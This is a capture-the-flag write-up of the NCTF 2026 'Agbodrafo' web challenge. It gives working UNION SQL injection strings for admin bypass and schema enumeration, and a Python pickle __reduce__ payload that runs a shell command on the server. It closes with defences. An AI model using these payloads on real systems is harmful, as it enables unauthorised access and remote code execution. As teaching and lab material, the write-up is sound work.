---
title: "NCTF 2026: Agbodrafo (SQLi + pickle RCE)"
description: "Becoming admin through SQL injection, then running code through pickle deserialization."
date: 2026-11-30 10:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (SQLi + deserialization) |
| **Flag** | `NCTF{c293bd1ec5912fe0dfcf548c}` |
| **Solved By** | **5KY11D01** |

---

![Agbodrafo: overview](/assets/img/posts/nctf/nctf-agbodrafo-01-brief.svg){: .shadow .rounded-10 }


### Agbodrafo write-up

A "medical" portal. The goal: reach the admin panel and read the flag. The solution is a **chain** of two flaws: you become admin through SQLi, then you run code through an unsafe deserialization.

#### Step 1: UNION SQLi at login (SQLite backend)

The query looks like:

```sql
SELECT user_id, username, something, is_admin FROM users WHERE username = '<INPUT>' AND password = '...'
```

We inject a **UNION query** that returns a fabricated row with `is_admin = 1`. Guessing four columns and their roles (`user_id=col1`, `username=col2`, `is_admin=col4`):

```
username = ' UNION SELECT 1,'pwned',3,1-- -
```

The `1` in the fourth column forces `is_admin = 1`. Since the page **reflects the session `username`**, that column also serves as an **exfiltration channel**: we can place sub-queries (`(SELECT ...)`) in it to read other tables. To enumerate the schema:

```
username = ' UNION SELECT name,2,3,4 FROM sqlite_master-- -
username = ' UNION SELECT group_concat(name),2,3,1 FROM pragma_table_info('users')-- -
```

#### Step 2: RCE through `pickle` (unsafe deserialization)

Once admin, the dashboard accepts a "note" serialized as **pickle** (base64): `/dashboard?note=<base64>`. But `pickle.loads` **runs code** on deserialization (the `__reduce__` method). We craft a malicious object:

```python
import pickle, base64, subprocess
class E:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/flags/flag.txt'],))
print(base64.b64encode(pickle.dumps(E())).decode())
```

We send the base64 in `note`; on deserialization the server runs `cat /flags/flag.txt` and the result appears, giving the flag.

#### The logic behind the challenge

The thread is the **exploitation chain**: a "medium" flaw (becoming admin) unlocks an admin-only surface that hides a "critical" flaw (RCE). This is everyday real-world pentesting: rarely a single flaw, often a sequence. Teaching-wise, the challenge exposes two great classics: SQL injection (here in UNION mode, where the reflected response is your exfiltration window) and the danger of `pickle`, which is **not** a data format but a **serialized program**.

#### How to defend against it

For the SQLi: **parameterized queries** (`cur.execute("... WHERE username = ?", (u,))`), never string concatenation. For the RCE: **never deserialize client-supplied data with `pickle`**. Use an inert data format (JSON); if a complex object is required, sign the data (HMAC) or use a safe format. Finally, least privilege: the web process should not be able to read `/flags/flag.txt`.


![Agbodrafo: exploit run](/assets/img/posts/nctf/nctf-agbodrafo-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
